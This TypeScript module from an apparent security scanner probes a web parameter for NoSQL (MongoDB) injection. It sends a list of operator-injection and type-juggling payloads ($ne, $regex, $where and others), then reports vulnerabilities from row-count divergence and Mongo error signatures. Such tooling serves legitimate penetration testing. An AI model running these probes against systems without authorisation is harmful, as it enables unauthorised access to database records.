import { escapeRegex } from "../core/text.js";
import { differential, type Variant, type DifferentialCase } from "../strategies/differential.js";
import { writeArtifact } from "../core/artifacts.js";

/** NoSQL injection differential: operator injection ($ne/$gt/$regex/$where),
 *  type-juggling ([] | 0 | null | {} values), and Mongo grammar errors.
 *  Confirmation = row-count divergence (multi-match vs single-match vs none)
 *  or Mongo error signature. The count oracle and the Mongo error regex are
 *  module-local; baseline collection, the variant loop, admissibility (login
 *  wall / soft-404 / WAF / 200-denial) and case records come from
 *  strategies/differential (whose judge is core/verdict). */

export interface NosqliInput {
  readonly url: string;
  readonly method?: string;
  readonly param: string;
  readonly in?: "query" | "body";
  readonly bodyTemplate?: string;
  readonly outputRoot: string;
  readonly cookie?: string;
  readonly bearer?: string;
  readonly headers?: Record<string, string>;
  readonly proxy?: string;
  readonly timeoutMs?: number;
  /** expected distinct semantics: single-object endpoints (GET /x/:id) vs lists */
  readonly expectList?: boolean;
}
export interface NosqliCase {
  readonly vector: string;
  readonly payload: string;
  readonly status: number;
  readonly len: number;
  readonly count: number | null;
  readonly signal: string | null;
}
export interface NosqliResult {
  readonly probed: number;
  readonly confirmed: { vector: string; payload: string; evidence: string }[];
  readonly leads: { vector: string; payload: string; evidence: string }[];
  readonly cases: NosqliCase[];
  readonly artifacts: { path: string; bytes: number }[];
}

const MONGO_ERR = /MongoError|BSONError|MongoServerError|Cast to ObjectId failed|mongo\\.js|topology|ns not found|\\$where|\\$ne is not|unknown top level operator/i;

const countRows = (body: string): number | null => {
  try {
    const j = JSON.parse(body) as unknown;
    if (Array.isArray(j)) return j.length;
    if (j && typeof j === "object") {
      const o = j as Record<string, unknown>;
      if (Array.isArray(o["data"])) return (o["data"] as unknown[]).length;
      if (Array.isArray(o["results"])) return (o["results"] as unknown[]).length;
      if (Array.isArray(o["items"])) return (o["items"] as unknown[]).length;
      if (typeof o["modified"] === "number") return o["modified"];
      if (typeof o["matched"] === "number") return o["matched"];
      return Object.keys(o).length > 0 ? 1 : 0;
    }
    return null;
  } catch { return null; }
};

/** 运算符注入: $ne全部命中 / $gt / $regex / $where / $exist语义 */
const VECTORS: { v: string; p: string }[] = [
  { v: "operator-$ne", p: '{"$ne":null}' },
  { v: "operator-$ne-string", p: '{"$ne":"___nonexistent___"}' },
  { v: "operator-$gt", p: '{"$gt":""}' },
  { v: "operator-$regex-any", p: '{"$regex":".*"}' },
  { v: "operator-$exists", p: '{"$exists":true}' },
  { v: "operator-$where", p: '{"$where":"1==1"}' },
  { v: "type-juggle-array", p: "[]" },
  { v: "type-juggle-null", p: "null" },
  { v: "type-juggle-zero", p: "0" },
  { v: "type-juggle-object", p: "{}" },
];

export const probeNosqli = async (input: NosqliInput): Promise<NosqliResult> => {
  const method = input.method ?? (input.in === "body" ? "POST" : "GET");
  const where = input.in ?? "query";
  /** The request that carries one raw param value — baseline and variants share it. */
  const specFor = (rawValue: string): { url: string; body?: string } => {
    if (where === "body") {
      const tpl = input.bodyTemplate ?? "{}";
      const body = tpl.replace(new RegExp(`("${escapeRegex(input.param)}"\\s*:\\s*)("[^"]*"|\\[[^\\]]*\\]|\\{[^}]*\\}|[^,}]*)`), `$1${rawValue}`);
      return { url: input.url, body };
    }
    const u = new URL(input.url);
    u.searchParams.set(input.param, rawValue);
    return { url: u.toString() };
  };
  const baseVal = where === "body" ? (new RegExp(`"${escapeRegex(input.param)}"\\s*:\\s*"([^"]*)"`).exec(input.bodyTemplate ?? "{}")?.[1] ?? "x") : (new URL(input.url).searchParams.get(input.param) ?? "x");
  const baseSpec = specFor(JSON.stringify(baseVal));
  const headers: Record<string, string> = { ...(input.bearer ? { authorization: `Bearer ${input.bearer}` } : {}), ...(input.headers ?? {}) };
  const payloadOf = new Map<string, string>(VECTORS.map(({ v, p }) => [v, p]));

  /** The module's case record from a full response (the engine keeps only a 160-char prefix). */
  const record = (vector: string, payload: string, r: { status: number; bytes: number; body: string }): NosqliCase =>
    ({ vector, payload, status: r.status, len: r.bytes, count: countRows(r.body), signal: MONGO_ERR.test(r.body) ? "mongo-error" : null });
  const r = await differential(
    { ...baseSpec, method, headers: baseSpec.body ? { "content-type": "application/json", ...headers } : headers, identity: { kind: "cookie", value: input.cookie } },
    VECTORS.map(({ v, p }): Variant => ({ name: v, mutate: () => ({ ...specFor(p), method, headers: specFor(p).body ? { "content-type": "application/json", ...headers } : headers, identity: { kind: "cookie", value: input.cookie } }) })),
    {
      outputRoot: input.outputRoot,
      artifactName: "nosqli_cases.json",
      proxy: input.proxy,
      timeoutMs: input.timeoutMs ?? 15_000,
      // The Mongo error signature lives on 4xx/5xx bodies that judge calls "error", so the
      // oracle must see every response.
      oracleOnAny: true,
      // The oracle sees the FULL body: it extracts the row count / error signal and hands the
      // finished case record back through `data` (the engine keeps only a 160-char prefix).
      oracle: ({ response, variant }) => {
        const c = record(variant.name, payloadOf.get(variant.name)!, response);
        if (c.signal) return { hit: false, note: "mongo-error", data: c };
        return { hit: false, data: c };
      },
      extra: (cases) => ({ probed: cases.length }),
    },
  );

  const base = record("baseline", JSON.stringify(baseVal), r.baseline ?? { status: 0, bytes: 0, body: "" });
  const cases: NosqliCase[] = [base, ...r.cases.map((c) => c.data as NosqliCase)];
  const confirmed: NosqliResult["confirmed"] = [];
  const leads: NosqliResult["leads"] = [];
  for (const c of r.cases) {
    const rec = c.data as NosqliCase;
    if (rec.signal) { leads.push({ vector: rec.vector, payload: rec.payload, evidence: `Mongo error signature (status ${rec.status})` }); continue; }
    if (rec.status >= 200 && rec.status < 300 && base.count !== null && rec.count !== null) {
      // Only real content is read. judge's "same-as-baseline" means the page did not change at all — the
      // operator was ignored; any other miss (login/soft-404/WAF/denial) is a non-evidence page whose
      // JSON merely parses. Neither is an oracle.
      if (c.verdict.kind === "miss") continue;
      // $ne等"全命中"语义: 行数显著多于基线(或修改计数>1) = 运算符被解析执行
      if (rec.count > Math.max(base.count, 1)) confirmed.push({ vector: rec.vector, payload: rec.payload, evidence: `row/modified count ${rec.count} vs baseline ${base.count} — operator executed as query (${c.verdict.evidence})` });
      else if (rec.count !== base.count) leads.push({ vector: rec.vector, payload: rec.payload, evidence: `count divergence ${base.count}→${rec.count}` });
    }
  }

  const artifacts = [
    r.artifact,
    await writeArtifact(input.outputRoot, "nosqli_findings.md", ["# NoSQL injection", "", `confirmed: ${confirmed.length}, leads: ${leads.length}`, "", ...confirmed.map(f => `- **CONFIRMED [${f.vector}]** \`${f.payload}\` — ${f.evidence}`), ...leads.map(f => `- lead [${f.vector}] \`${f.payload}\` — ${f.evidence}`)].join("\n")),
  ];
  return { probed: cases.length, confirmed, leads, cases, artifacts };
};
